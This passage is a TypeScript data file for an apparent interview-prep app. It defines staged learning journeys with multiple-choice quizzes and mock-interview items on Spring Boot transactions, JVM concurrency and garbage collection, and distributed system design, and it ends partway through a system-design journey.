import type { Journey } from "../types/interview";

export const JOURNEYS: Journey[] = [
  // =========================================================================
  // PILLAR 1: JAVA 21+ & SPRING BOOT 3.X (3 JOURNEYS: L5 -> L6 -> L7)
  // =========================================================================
  {
    id: "journey-java-senior-core",
    track: "java-spring",
    tier: "senior",
    tierLabel: "Senior L5",
    title: "Spring Transactions, AOP Proxies & Concurrency",
    subtitle:
      "Eliminate self-invocation bugs, N+1 Hibernate queries, and ForkJoinPool starvation in production",
    theme: "emerald",
    emoji: "☕",
    sourceInspiration: "Baeldung • Reflectoring.io • Spring.io",
    description:
      "Master the exact Spring Boot internals and Java concurrency traps that separate true Senior engineers from annotation users.",
    storySetting:
      "A high-volume billing service is dropping rollbacks and stalling under peak traffic—trace every proxy and thread pool.",
    trophyName: "Spring Internals Specialist",
    stages: [
      {
        id: "j-java-s1-lesson",
        journeyId: "journey-java-senior-core",
        order: 1,
        title: "Deep-Dive: @Transactional Proxies & JPA N+1",
        subtitle: "Read the core lesson on CGLIB proxies, rollback rules & EntityGraphs",
        type: "lesson",
        xpReward: 45,
        estimatedMinutes: 9,
        storyIntro:
          "Study how Spring wraps beans with dynamic proxies and why Hibernate lazy collections explode under load.",
        lessonId: "lesson-js-int-tx-jpa",
        linkedQuestionId: "js-int-transactional",
      },
      {
        id: "j-java-s2-drill",
        journeyId: "journey-java-senior-core",
        order: 2,
        title: "Concept & Code Trap Drill",
        subtitle: "Spot subtle Spring AOP, checked exception, and ThreadPool bugs",
        type: "concept_drill",
        xpReward: 60,
        estimatedMinutes: 6,
        storyIntro:
          "Review 3 real production Spring Boot snippets and identify the exact bug before it hits prod.",
        quizItems: [
          {
            id: "java-c1",
            category: "Spring AOP",
            codeSnippet: `@Service\npublic class BillingService {\n  public void run() { this.charge(); }\n  @Transactional(propagation = REQUIRES_NEW)\n  public void charge() throws CheckedPaymentEx { ... }\n}`,
            question: "Which TWO bugs exist in this Spring Boot service?",
            options: [
              "Self-invocation bypasses the proxy AND checked exceptions don't trigger rollback by default",
              "REQUIRES_NEW is deprecated AND @Service cannot have checked exceptions",
              "charge() must be private AND static",
              "Spring only proxies interfaces, never concrete classes",
            ],
            correctIndex: 0,
            explanation:
              "Calling `this.charge()` bypasses Spring's AOP proxy completely, and Spring only rolls back on unchecked `RuntimeException`/`Error` unless `rollbackFor` is specified.",
            staffTakeaway:
              "Also beware nested `REQUIRES_NEW` inside an active outer transaction: it checks out 2 simultaneous HikariCP connections per thread and can deadlock the entire pool!",
          },
          {
            id: "java-c2",
            category: "Concurrency",
            question:
              "Why is calling blocking HTTP/JDBC I/O inside `CompletableFuture.supplyAsync(fn)` (without an Executor arg) dangerous in a Spring Boot API?",
            options: [
              "CompletableFuture is single-threaded",
              "It uses ForkJoinPool.commonPool() (sized to CPU cores - 1), starving all parallel streams and async tasks across the JVM",
              "It disables Garbage Collection",
              "It ignores HTTP headers",
            ],
            correctIndex: 1,
            explanation:
              "Blocking I/O inside `ForkJoinPool.commonPool()` quickly saturates its small CPU-bound worker threads, stalling unrelated parallel streams and futures JVM-wide.",
            staffTakeaway:
              "Always supply a dedicated bounded `ThreadPoolExecutor` (or Java 21 Virtual Thread executor with a downstream Semaphore bulkhead) plus explicit `orTimeout()`.",
          },
          {
            id: "java-c3",
            category: "JPA Performance",
            question:
              "What happens if you combine `JOIN FETCH` on a `@OneToMany` collection with Spring Data `Pageable`?",
            options: [
              "PostgreSQL automatically optimizes the LIMIT/OFFSET",
              "Hibernate emits HHH90003004, loads ALL matching rows into JVM heap memory, and paginates in-memory (OOM risk)",
              "Spring throws a compile-time error",
              "Only 1 child row is returned",
            ],
            correctIndex: 1,
            explanation:
              "SQL row-level LIMIT cannot safely slice joined 1-to-N rows, so Hibernate fetches the entire result set into RAM. Fix via 2-step ID pagination or DTO projection.",
            staffTakeaway:
              "Enable `hibernate.query.fail_on_pagination_over_collection_fetch=true` in CI/test so collection pagination regressions fail deterministically.",
          },
        ],
      },
      {
        id: "j-java-s3-incident",
        journeyId: "journey-java-senior-core",
        order: 3,
        title: "Production Incident Triage",
        subtitle: "Diagnose HikariCP & transaction deadlocks under flash-sale load",
        type: "incident_case",
        xpReward: 75,
        estimatedMinutes: 7,
        storyIntro:
          "At 9:01 AM, checkout p99 spikes from 80ms to 30,000ms and logs flood with `HikariPool-1 - Connection is not available`.",
        quizItems: [
          {
            id: "java-inc1",
            category: "Production Incident",
            scenario:
              "Thread dumps show 180 Tomcat threads waiting on HikariCP (`max-pool-size=20`), while the 20 active connections are idle inside a method calling Stripe's HTTP API inside `@Transactional`.",
            question: "What is the highest-leverage immediate architectural fix?",
            options: [
              "Increase HikariCP `maximum-pool-size` to 250",
              "Move the Stripe HTTP call outside `@Transactional`, set `open-in-view: false`, and use a PENDING -> CONFIRMED state machine",
              "Add `@Async` to the controller",
              "Switch PostgreSQL to READ UNCOMMITTED",
            ],
            correctIndex: 1,
            explanation:
              "Holding a DB connection open across slow external HTTP I/O starves any pool size. Keep DB transactions millisecond-short and run remote calls outside the transaction.",
            staffTakeaway:
              "Never hold a JDBC connection across network I/O. Pair `open-in-view: false` with `leak-detection-threshold` to catch regressions early.",
          },
          {
            id: "java-inc2",
            category: "Locking Trade-Off",
            scenario:
              "500 concurrent users try to buy the last 5 concert tickets on the same `event_id` row.",
            question:
              "Why does JPA `@Version` optimistic locking perform poorly on this hot row compared to atomic conditional SQL or `FOR UPDATE`?",
            options: [
              "`@Version` does not work on PostgreSQL",
              "499 of 500 concurrent requests fail with `OptimisticLockException`, causing massive CPU/DB retry storms",
              "`@Version` locks the entire database table",
              "`@Version` disables ACID durability",
            ],
            correctIndex: 1,
            explanation:
              "Optimistic locking shines under low contention. On a single hot row, almost every concurrent commit collides and retries, wasting DB cycles.",
            staffTakeaway:
              "Use atomic conditional SQL (`UPDATE ... WHERE remaining >= :qty`) or Redis Lua reservation + async DB settlement for flash-sale hot keys.",
          },
        ],
      },
      {
        id: "j-java-s4-boss",
        journeyId: "journey-java-senior-core",
        order: 4,
        title: "Boss Defense: @Transactional & Concurrency Mock",
        subtitle: "Defend Spring proxy & concurrency fixes under interviewer pushback",
        type: "boss_mock",
        xpReward: 100,
        estimatedMinutes: 15,
        storyIntro:
          "Face a Staff Java Interviewer probing Spring AOP internals, HikariCP deadlocks, and bounded concurrency.",
        linkedQuestionId: "js-int-transactional",
        bossTitle: "Principal Java Runtime Reviewer",
        bossRole: "Spring Internals & Concurrency Panel",
        bossTaunt:
          "Fixing self-invocation is Junior/Mid trivia. Convince me your `REQUIRES_NEW` fix won't deadlock HikariCP at 10k RPS.",
        quizItems: [
          {
            id: "java-boss1",
            category: "Boss Defense",
            question:
              "An outer `@Transactional` method calls an extracted collaborator annotated with `@Transactional(REQUIRES_NEW)`. Your HikariCP pool size is 16 and 20 requests arrive simultaneously. What happens?",
            options: [
              "Spring reuses the same connection safely",
              "Pool starvation / deadlock: 16 threads each hold 1 outer connection and block waiting for a 2nd connection that never becomes free",
              "HikariCP automatically doubles its pool size",
              "Postgres rolls back the outer transaction immediately",
            ],
            correctIndex: 1,
            explanation:
              "Each `REQUIRES_NEW` suspends the outer transaction (keeping its connection checked out) and requests a second connection. When all 16 connections are held by outer transactions, none remain for inner calls.",
            staffTakeaway:
              "Make the outer orchestrator non-transactional or use `TransactionTemplate` with explicit bounded concurrency.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-java-staff-jvm-jpa",
    track: "java-spring",
    tier: "staff",
    tierLabel: "Staff L6",
    title: "JVM Internals, Virtual Threads, ZGC & High-Performance JPA",
    subtitle:
      "Project Loom pinning, JMM happens-before, Generational ZGC, and Vlad Mihalcea persistence tuning",
    theme: "emerald",
    emoji: "⚡",
    sourceInspiration: "Inside Java • Vlad Mihalcea • Java Specialists",
    description:
      "Go under the hood of Java 21+ runtimes and PostgreSQL/Hibernate persistence to crush Staff-level JVM performance interviews.",
    storySetting:
      "Your payment gateway migrated to Java 21 Virtual Threads, yet p99 latency just jumped from 12ms to 650ms.",
    trophyName: "JVM & Persistence Architect",
    stages: [
      {
        id: "j-java-l6-1",
        journeyId: "journey-java-staff-jvm-jpa",
        order: 1,
        title: "Deep-Dive: HikariCP Sizing & JPA Locking",
        subtitle: "Master pool sizing physics, OSIV=false, and Hibernate batching",
        type: "lesson",
        xpReward: 50,
        estimatedMinutes: 11,
        storyIntro:
          "Learn Vlad Mihalcea's battle-tested patterns for scaling Spring Data JPA under extreme write contention.",
        lessonId: "lesson-js-staff-jpa-hikari-locking",
        linkedQuestionId: "js-adv-hikari-jpa-locking",
      },
      {
        id: "j-java-l6-2",
        journeyId: "journey-java-staff-jvm-jpa",
        order: 2,
        title: "JVM Loom, JMM & GC Drill",
        subtitle: "Carrier thread pinning, happens-before edges, and ZGC vs G1GC",
        type: "concept_drill",
        xpReward: 65,
        estimatedMinutes: 6,
        storyIntro:
          "Diagnose low-level Java 21+ concurrency, memory visibility, and GC pause anomalies.",
        quizItems: [
          {
            id: "jvm-c1",
            category: "Project Loom",
            question:
              "On Java 21, why does a `synchronized` block wrapping a blocking HTTP call cause severe p99 latency spikes with Virtual Threads?",
            options: [
              "`synchronized` throws an exception on Virtual Threads",
              "It pins the Virtual Thread to its OS carrier thread during blocking I/O, starving the carrier pool",
              "It disables JIT compilation",
              "It forces a Full GC on every call",
            ],
            correctIndex: 1,
            explanation:
              "On Java 21, monitor entry inside `synchronized` pins the virtual thread to its carrier thread. Replacing it with `ReentrantLock` allows clean unmounting (and JEP 491 in Java 24 resolves monitor pinning at the JVM level).",
            staffTakeaway:
              "Use JFR (`jdk.VirtualThreadPinned`) in staging/prod and pair Virtual Threads with `Semaphore` bulkheads so you don't overwhelm DB pools.",
          },
          {
            id: "jvm-c2",
            category: "Hibernate Batching",
            question:
              "Why does `@GeneratedValue(strategy = GenerationType.IDENTITY)` silently disable Hibernate JDBC insert batching?",
            options: [
              "JDBC does not support batching with auto-increment columns in SQL",
              "Hibernate must execute each INSERT immediately to retrieve the DB-generated primary key for its persistence context",
              "IDENTITY columns are read-only",
              "Hibernate only batches UPDATE statements",
            ],
            correctIndex: 1,
            explanation:
              "Hibernate needs the entity ID immediately upon `persist()`. Switching to `GenerationType.SEQUENCE` with `allocationSize = 50` pre-allocates IDs and unlocks true JDBC batching.",
            staffTakeaway:
              "Always pair `SEQUENCE` (with pooled optimizer) + `hibernate.jdbc.batch_size=50` + `order_inserts=true` for bulk writes.",
          },
        ],
      },
      {
        id: "j-java-l6-3",
        journeyId: "journey-java-staff-jvm-jpa",
        order: 3,
        title: "Staff Trade-Off: G1GC vs. Generational ZGC",
        subtitle: "Pick the right collector and diagnose hidden Virtual Thread OOMs",
        type: "incident_case",
        xpReward: 80,
        estimatedMinutes: 7,
        storyIntro:
          "A trading API with a 64GB heap suffers 180ms p999 pauses every 90 seconds under G1GC.",
        quizItems: [
          {
            id: "jvm-inc1",
            category: "GC Tuning",
            question:
              "When should you switch a latency-sensitive 64GB-heap service from G1GC to Generational ZGC (`-XX:+UseZGC -XX:+ZGenerational`)?",
            options: [
              "When you need sub-millisecond (<1ms) GC pauses regardless of heap size and can afford ~10–15% extra memory headroom",
              "When running inside a 256MB container with 1 vCPU",
              "Only when using Spring WebFlux",
              "Never—G1GC always has lower tail latency than ZGC",
            ],
            correctIndex: 0,
            explanation:
              "Generational ZGC performs concurrent relocation with colored pointers/load barriers, keeping pauses under 1ms even on multi-hundred-GB heaps, provided enough headroom exists to avoid allocation stalls.",
            staffTakeaway:
              "Verify with JFR allocation-rate profiles; if the container is memory-starved, ZGC allocation stalls will hurt worse than G1.",
          },
        ],
      },
      {
        id: "j-java-l6-4",
        journeyId: "journey-java-staff-jvm-jpa",
        order: 4,
        title: "Boss Defense: Loom Pinning, JMM & ZGC",
        subtitle: "Launch into a Staff-level JVM & HikariCP Mock Interview",
        type: "boss_mock",
        xpReward: 110,
        estimatedMinutes: 20,
        storyIntro:
          "Defend your Java 21 Virtual Threads migration, JMM visibility guarantees, and GC choice.",
        linkedQuestionId: "js-adv-jmm-gc",
        bossTitle: "Staff JVM Performance Engineer",
        bossRole: "Runtime & Persistence Panel",
        bossTaunt:
          "Virtual Threads aren't magic. Explain carrier pinning, ThreadLocal OOM traps, and why you didn't just use WebFlux.",
        quizItems: [
          {
            id: "jvm-boss1",
            category: "Boss Defense",
            question:
              "Why can reusing heavy objects inside `ThreadLocal` (e.g., 1MB byte buffers) crash a service right after migrating from a 200-thread Tomcat pool to Virtual Threads?",
            options: [
              "`ThreadLocal` is removed in Java 21",
              "With 200 platform threads you held 200MB; with 50,000 concurrent Virtual Threads each gets its own `ThreadLocal` copy -> instant 50GB OOM!",
              "Virtual Threads share one global `ThreadLocal`",
              "ZGC cannot collect `ThreadLocal` objects",
            ],
            correctIndex: 1,
            explanation:
              "Virtual threads are cheap and numerous—never pool heavy mutable resources in `ThreadLocal`. Use `ScopedValue` for immutable per-request context.",
            staffTakeaway:
              "Audit every `ThreadLocal` in your codebase (and third-party libs) before enabling `spring.threads.virtual.enabled=true`.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-java-principal-distributed",
    track: "java-spring",
    tier: "principal",
    tierLabel: "Principal L7+",
    title: "Spring Modulith, Transactional Outbox & Enterprise Spring AI",
    subtitle:
      "Modular Monoliths vs. microservices, Debezium CDC, OpenTelemetry cardinality, and Spring AI Advisors",
    theme: "emerald",
    emoji: "👑",
    sourceInspiration: "Spring.io • Microservices.io • Reflectoring.io",
    description:
      "Lead enterprise Java platform architecture with Spring Modulith, bullet-proof Kafka/Outbox consistency, and production Spring AI.",
    storySetting:
      "Leadership wants 18 microservices + an LLM incident copilot for a 12-engineer org. Guide them to a Principal architecture.",
    trophyName: "Principal Java Architect",
    stages: [
      {
        id: "j-java-l7-1",
        journeyId: "journey-java-principal-distributed",
        order: 1,
        title: "Deep-Dive: Modulith, OTel & Spring AI",
        subtitle: "Read the Principal guide on Spring Boot 3 observability & Spring AI",
        type: "lesson",
        xpReward: 55,
        estimatedMinutes: 10,
        storyIntro:
          "Understand when Modular Monoliths beat microservices and how Spring AI Advisors cleanly wrap enterprise LLMs.",
        lessonId: "lesson-js-staff-observability-modulith-springai",
        linkedQuestionId: "js-adv-modulith-observability-springai",
      },
      {
        id: "j-java-l7-2",
        journeyId: "journey-java-principal-distributed",
        order: 2,
        title: "Distributed Spring & Outbox Drill",
        subtitle: "Dual-write elimination, Debezium CDC, and W3C trace propagation",
        type: "concept_drill",
        xpReward: 70,
        estimatedMinutes: 6,
        storyIntro:
          "Prove you can eliminate Postgres-to-Kafka dual-write drift without resorting to 2-Phase Commit.",
        quizItems: [
          {
            id: "dist-c1",
            category: "Transactional Outbox",
            question:
              "Why is the Transactional Outbox + Debezium CDC preferred over directly calling `kafkaTemplate.send()` right after `orderRepo.save()`?",
            options: [
              "KafkaTemplate cannot run inside Spring Boot",
              "Direct DB commit + Kafka publish is a non-atomic dual write; a crash between them permanently desyncs DB and Kafka, whereas Outbox writes both in one local ACID transaction",
              "Debezium eliminates the need for idempotent consumers",
              "Outbox reduces PostgreSQL disk usage to zero",
            ],
            correctIndex: 1,
            explanation:
              "Outbox guarantees at-least-once event publication atomically with the DB commit; pair it with an idempotent consumer (`processed_events` unique constraint) for effectively-once processing.",
            staffTakeaway:
              "Embed W3C `traceparent` in the outbox row so OpenTelemetry traces remain unbroken from HTTP request through Debezium and Kafka consumers.",
          },
        ],
      },
      {
        id: "j-java-l7-3",
        journeyId: "journey-java-principal-distributed",
        order: 3,
        title: "Resilience & Observability Incident",
        subtitle: "Stop Prometheus cardinality explosions and retry storms",
        type: "incident_case",
        xpReward: 85,
        estimatedMinutes: 7,
        storyIntro:
          "Prometheus just OOM-crashed after a new Spring Boot 3 release, and a downstream blip caused a 6x retry storm.",
        quizItems: [
          {
            id: "dist-inc1",
            category: "Observability",
            question:
              "A developer added `.tag(\"orderId\", order.getId())` to a Micrometer `Counter`. Why did Prometheus OOM within 20 minutes?",
            options: [
              "Micrometer counters cannot accept String tags",
              "High-cardinality unbounded tags create millions of distinct time-series in Prometheus; `orderId` belongs on OpenTelemetry trace spans and structured logs, not metric tags",
              "Prometheus only supports numeric values",
              "It caused a Java deadlock",
            ],
            correctIndex: 1,
            explanation:
              "Every unique label tuple allocates a new time-series in Prometheus memory. Keep metric tags bounded (HTTP method, route template, status class).",
            staffTakeaway:
              "Add a Micrometer `MeterFilter.maximumAllowableTags(...)` guardrail in your shared Spring Boot platform starter.",
          },
        ],
      },
      {
        id: "j-java-l7-4",
        journeyId: "journey-java-principal-distributed",
        order: 4,
        title: "Boss Defense: Modulith & Spring AI RFC",
        subtitle: "Defend Modular Monolith + Spring AI architecture to a VP panel",
        type: "boss_mock",
        xpReward: 120,
        estimatedMinutes: 20,
        storyIntro:
          "Present and defend your Principal Java architecture recommendation.",
        linkedQuestionId: "js-adv-modulith-observability-springai",
        bossTitle: "VP of Platform Engineering",
        bossRole: "Principal Java Architecture Board",
        bossTaunt:
          "Everyone else is splitting into microservices. Why are you pitching a Modular Monolith—and how do you keep Spring AI from taking down checkout?",
        quizItems: [
          {
            id: "dist-boss1",
            category: "Boss Defense",
            question:
              "What is the safest Resilience4j wrapping order when calling an external LLM API from a Spring Boot service?",
            options: [
              "No timeout, infinite retries",
              "Bulkhead (limit max concurrent LLM calls) + TimeLimiter (strict timeout) + CircuitBreaker (fast-fail on outage) + bounded jittered Retry only on transient 429/503 with fallback",
              "Only a `@Transactional` annotation",
              "Run it on the Netty event loop directly",
            ],
            correctIndex: 1,
            explanation:
              "LLM APIs have multi-second tail latency and rate limits; Bulkhead + TimeLimiter + CircuitBreaker isolate the blast radius so core APIs stay healthy.",
            staffTakeaway:
              "Always pair LLM integrations with a deterministic fallback (e.g., static runbook search) when the circuit opens.",
          },
        ],
      },
    ],
  },

  // =========================================================================
  // PILLAR 2: SYSTEM DESIGN & DISTRIBUTED ARCHITECTURE (3 JOURNEYS)
  // =========================================================================
  {
    id: "journey-sd-senior-core",
    track: "system-design",
    tier: "senior",
    tierLabel: "Senior L5",
    title: "High-Scale APIs, Rate Limiting, Caching & Real-Time Feeds",
    subtitle:
      "Token buckets, Redis Lua atomicity, hybrid fan-out, and cache stampede protection",
    theme: "indigo",
    emoji: "🏛️",
    sourceInspiration: "ByteByteGo • Hello Interview • System Design Primer",
    description:
      "Lock down the classic Senior System Design building blocks with crisp capacity math, atomic primitives, and failure-mode awareness.",
    storySetting:
      "Your API gateway is absorbing 500k RPS and viral celebrity posts are melting Redis—architect clean defenses.",
    trophyName: "Distributed Systems Builder",
    stages: [
      {
        id: "j-sd-s1",
        journeyId: "journey-sd-senior-core",
        order: 1,
        title: "Deep-Dive: Rate Limiting & Event Streams",
        subtitle: "Study distributed rate limiters, Kafka partitioning, and backpressure",
        type: "lesson",
        xpReward: 45,
        estimatedMinutes: 10,
        storyIntro:
          "Build rock-solid intuition for gateway traffic shaping and async event decoupling.",
        lessonId: "lesson-sd-int-ratelimit-events",
        linkedQuestionId: "sd-int-rate-limiter",
      },
      {
        id: "j-sd-s2",
        journeyId: "journey-sd-senior-core",
        order: 2,
        title: "Scaling & Caching Trap Drill",
        subtitle: "Spot Redis race conditions, hot keys, and fan-out bottlenecks",
        type: "concept_drill",
        xpReward: 60,
        estimatedMinutes: 6,
        storyIntro:
          "Test your reflexes on the 3 most common Senior System Design follow-up probes.",
        quizItems: [
          {
            id: "sd-c1",
            category: "Rate Limiting",
            question:
              "Why do multiple API gateway pods doing `GET count` -> check -> `INCR count` in Redis allow tenants to bypass rate limits under burst traffic?",
            options: [
              "Redis is eventually consistent on a single node",
              "Non-atomic read-modify-write race condition across pods; solve with a single atomic Redis Lua script",
              "HTTP/2 bypasses Redis",
              "GET returns stale values from yesterday",
            ],
            correctIndex: 1,
            explanation:
              "Two gateways can read `count = 99` concurrently before either increments. A Redis Lua script executes atomically in Redis's single-threaded command loop.",
            staffTakeaway:
              "Also specify fail-open vs. fail-closed policy when Redis is unreachable (usually fail-open with local in-memory emergency limiter for public APIs, fail-closed for sensitive billing/auth).",
          },
          {
            id: "sd-c2",
            category: "Social Feeds",
            question:
              "How does Twitter/X solve the 'Celebrity Problem' (a user with 80M followers tweeting) in a Home Timeline design?",
            options: [
              "Push the tweet ID to all 80M Redis timeline lists synchronously",
              "Hybrid Fan-Out: push (fan-out on write) for regular users, and pull-and-merge at read time for celebrities above a follower threshold",
              "Store all tweets in browser localStorage",
              "Disable caching for everyone",
            ],
            correctIndex: 1,
            explanation:
              "Pushing to 80M Redis lists creates massive write amplification and lag. Hybrid fan-out merges a user's precomputed Redis timeline with recent posts from the few celebrities they follow.",
            staffTakeaway:
              "Use time-sortable Snowflake IDs for cursor-based pagination so new tweets never shift offsets.",
          },
        ],
      },
      {
        id: "j-sd-s3",
        journeyId: "journey-sd-senior-core",
        order: 3,
        title: "Flash-Sale Cache Stampede Incident",
        subtitle: "Prevent thundering herds from crashing the primary database",
        type: "incident_case",
        xpReward: 75,
        estimatedMinutes: 7,
        storyIntro:
          "A hot product key's 60-second TTL expires during a flash sale—20,000 concurrent requests miss Redis and hammer PostgreSQL simultaneously.",
        quizItems: [
          {
            id: "sd-inc1",
            category: "Cache Stampede",
            question:
              "Which combination most effectively prevents a cache stampede (thundering herd) on hot catalog keys?",
            options: [
              "Set TTL to 1 second so data stays fresh",
              "Request coalescing (`singleflight`) + distributed lock / probabilistic early recomputation (XFetch) + stale-while-revalidate",
              "Delete Redis and query Postgres directly",
              "Turn off connection pooling",
            ],
            correctIndex: 1,
            explanation:
              "Singleflight collapses duplicate concurrent DB fetches per pod, while probabilistic early refresh refreshes hot keys *before* TTL expiration so readers never hit a cold miss.",
            staffTakeaway:
              "For extreme read hot keys (1M RPS on 1 SKU), add an L1 in-process Caffeine cache (e.g., 5s TTL) or replicate hot keys across N Redis shards (`key#0..N`).",
          },
        ],
      },
      {
        id: "j-sd-s4",
        journeyId: "journey-sd-senior-core",
        order: 4,
        title: "Boss Defense: Distributed Rate Limiter",
        subtitle: "Defend your 500k RPS rate limiter design in Mock Interview Studio",
        type: "boss_mock",
        xpReward: 100,
        estimatedMinutes: 20,
        storyIntro:
          "Walk a Principal interviewer through algorithm trade-offs, multi-region sync, and Redis outage behavior.",
        linkedQuestionId: "sd-int-rate-limiter",
        bossTitle: "Staff Infrastructure Architect",
        bossRole: "System Design Panel",
        bossTaunt:
          "Your Redis cluster in `us-east-1` just went unreachable. Do you fail open, fail closed, or melt the upstream services?",
        quizItems: [
          {
            id: "sd-boss1",
            category: "Boss Defense",
            question:
              "In a multi-region API gateway (US + EU + APAC), why is synchronous cross-region Redis quota checking on every request usually an anti-pattern?",
            options: [
              "Redis does not support TCP over WAN",
              "Cross-region WAN RTT (80–150ms) destroys the <5ms gateway latency budget; instead allocate regional token quotas or sync asynchronously via gossip/CRDT counters",
              "Rate limiters only run in one region",
              "HTTP 429 cannot be returned from EU",
            ],
            correctIndex: 1,
            explanation:
              "Keep the hot path local (<2ms) by giving each region a local quota slice or syncing sliding counters asynchronously, accepting tiny transient burst overshoot.",
            staffTakeaway:
              "Always state your latency budget (`<5ms`) explicitly before choosing between local eventual accuracy and global strict enforcement.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-sd-staff-ddia",
    track: "system-design",
    tier: "staff",
    tierLabel: "Staff L6",
    title: "DDIA Storage Engines, Quorums & Double-Entry Ledgers",
    subtitle:
      "LSM-trees vs. B-trees, Dynamo consistent hashing, tunable quorums, and idempotent FinTech ledgers",
    theme: "indigo",
    emoji: "💾",
    sourceInspiration: "DDIA (Kleppmann) • Database Internals • Dynamo Paper",
    description:
      "Master the deep storage and consistency internals that Staff engineers are expected to explain from first principles.",
    storySetting:
      "A global payment ledger hits 20k TPS and a distributed KV cluster suffers partition skew—engineer from first principles.",
    trophyName: "DDIA Distributed Specialist",
    stages: [
      {
        id: "j-sd-l6-1",
        journeyId: "journey-sd-staff-ddia",
        order: 1,
        title: "Deep-Dive: Consistency, Quorums & Caching",
        subtitle: "Master linearizability, CAP/PACELC, and multi-region cache invalidation",
        type: "lesson",
        xpReward: 50,
        estimatedMinutes: 12,
        storyIntro:
          "Connect DDIA consistency models directly to real production payment and caching architectures.",
        lessonId: "lesson-sd-adv-consistency-cache",
        linkedQuestionId: "sd-adv-payment-ledger",
      },
      {
        id: "j-sd-l6-2",
        journeyId: "journey-sd-staff-ddia",
        order: 2,
        title: "DDIA Storage & Quorum Drill",
        subtitle: "LSM-trees, Bloom filters, sloppy quorums, and Merkle trees",
        type: "concept_drill",
        xpReward: 65,
        estimatedMinutes: 6,
        storyIntro:
          "Sharpen your first-principles answers on Dynamo, Cassandra, and storage engine mechanics.",
        quizItems: [
          {
            id: "ddia-c1",
            category: "Consistency Models",
            question:
              "In a Dynamo-style KV store with `N=3, W=2, R=2` (`W + R > N`), why is strict linearizability STILL not guaranteed?",
            options: [
              "Because `2 + 2` is not greater than 3",
              "Sloppy quorums, concurrent writes with clock-skew LWW, or partial write failures (1 of 2 nodes persisted) can still expose stale or non-monotonic reads",
              "Consistent hashing disables quorums",
              "LSM-trees cannot perform reads",
            ],
            correctIndex: 1,
            explanation:
              "As Kleppmann details in DDIA, `W + R > N` only guarantees node overlap under strict quorums without edge cases; true linearizability requires consensus (Raft/Paxos) or read-repair synchronization.",
            staffTakeaway:
              "Citing why `W + R > N` ≠ linearizability immediately signals DDIA mastery to a Staff interviewer.",
          },
          {
            id: "ddia-c2",
            category: "FinTech Ledger",
            question:
              "In a 20,000 TPS payment ledger, a single mega-merchant account receives 4,000 credits/sec, serializing row locks. How do Staff engineers solve this hot-account bottleneck?",
            options: [
              "Use FLOAT columns instead of INTEGER cents",
              "Sub-Ledger Account Sharding: split the hot merchant into N virtual sub-accounts (e.g., 64 shards) for parallel writes and asynchronously sweep/aggregate to the master balance",
              "Turn off database transactions",
              "Cache the balance in client cookies",
            ],
            correctIndex: 1,
            explanation:
              "Sharding hot ledger accounts across N sub-accounts removes single-row lock contention while preserving exact double-entry accounting invariants.",
            staffTakeaway:
              "Combine integer minor units (`amount_cents`) + immutable double-entry rows + payload-hashed Idempotency Keys.",
          },
        ],
      },
      {
        id: "j-sd-l6-3",
        journeyId: "journey-sd-staff-ddia",
        order: 3,
        title: "Storage Engine Incident Triage",
        subtitle: "Debug LSM tombstone cliffs and Raft split-brain hazards",
        type: "incident_case",
        xpReward: 80,
        estimatedMinutes: 7,
        storyIntro:
          "Read latency on your Cassandra/Scylla cluster spiked 20x right after a bulk GDPR delete job ran.",
        quizItems: [
          {
            id: "ddia-inc1",
            category: "LSM Internals",
            question:
              "Why did range-scan read latency spike 20x immediately after deleting millions of rows in an LSM-tree database?",
            options: [
              "LSM-trees immediately zero out every disk sector synchronously",
              "Deletes write immutable Tombstone markers; range scans must traverse and filter millions of tombstones across SSTables until background compaction purges them",
              "Bloom filters crash on deletes",
              "WAL files lock all readers forever",
            ],
            correctIndex: 1,
            explanation:
              "In LSM-trees, deletes are append-only Tombstones. Heavy delete/TTL patterns require time-window partitioning (TWCS) so whole SSTables drop cleanly without tombstone scans.",
            staffTakeaway:
              "Never model a high-churn queue inside an LSM-tree database (classic Cassandra queue anti-pattern).",
          },
        ],
      },
      {
        id: "j-sd-l6-4",
        journeyId: "journey-sd-staff-ddia",
        order: 4,
        title: "Boss Defense: Double-Entry Payment Ledger",
        subtitle: "Defend your 20k TPS financial ledger architecture",
        type: "boss_mock",
        xpReward: 110,
        estimatedMinutes: 25,
        storyIntro:
          "Prove to a Principal FinTech Architect that money can never be lost or double-charged under crashes and retries.",
        linkedQuestionId: "sd-adv-payment-ledger",
        bossTitle: "Principal Payments Architect",
        bossRole: "FinTech Consistency Panel",
        bossTaunt:
          "A client retried the same Idempotency-Key with a different dollar amount, and Stripe timed out right after charging the card. Walk me through both.",
        quizItems: [
          {
            id: "ddia-boss1",
            category: "Boss Defense",
            question:
              "What should your Payment API return if a client reuses an existing `Idempotency-Key` with a DIFFERENT request payload hash?",
            options: [
              "Silently process the new amount",
              "Return HTTP 409 Conflict / 422 Unprocessable Entity rejecting the mismatched reuse without mutating state",
              "Return HTTP 200 with the old response and update the amount",
              "Delete the previous transaction",
            ],
            correctIndex: 1,
            explanation:
              "Storing the SHA-256 hash of the canonical request alongside the idempotency key catches buggy client retries immediately instead of silently hiding a wrong charge.",
            staffTakeaway:
              "Always pair idempotency keys with payload hashes, state machines (`STARTED`/`COMPLETED`), and async PSP webhook reconciliation.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-sd-principal-migrations",
    track: "system-design",
    tier: "principal",
    tierLabel: "Principal L7+",
    title: "Multi-Region DR, Zero-Downtime Migrations & Principal RFC Defense",
    subtitle:
      "Geo-pinned cells, GDPR residency, Expand-and-Contract CDC migrations, and executive trade-off defense",
    theme: "indigo",
    emoji: "🌍",
    sourceInspiration: "Hello Interview • Software Architecture: The Hard Parts • StaffEng",
    description:
      "Operate at Principal L7+ altitude: navigate extreme ambiguity, quantify multi-region cost/RPO/RTO, and execute zero-downtime 50TB migrations.",
    storySetting:
      "A 50TB single-region monolith needs EU GDPR residency, RPO < 5s, and a live billing extraction with zero downtime.",
    trophyName: "Principal Systems Strategist",
    stages: [
      {
        id: "j-sd-l7-1",
        journeyId: "journey-sd-principal-migrations",
        order: 1,
        title: "Deep-Dive: Staff+ Trade-Offs & Migrations",
        subtitle: "Study multi-region topologies and the 5-phase live migration dance",
        type: "lesson",
        xpReward: 55,
        estimatedMinutes: 12,
        storyIntro:
          "Master the exact Day-2 operational and migration frameworks that separate L7 Principal passes from L5 passes.",
        lessonId: "lesson-sd-staff-tradeoffs-migrations",
        linkedQuestionId: "sd-adv-staff-migration-multiregion",
      },
      {
        id: "j-sd-l7-2",
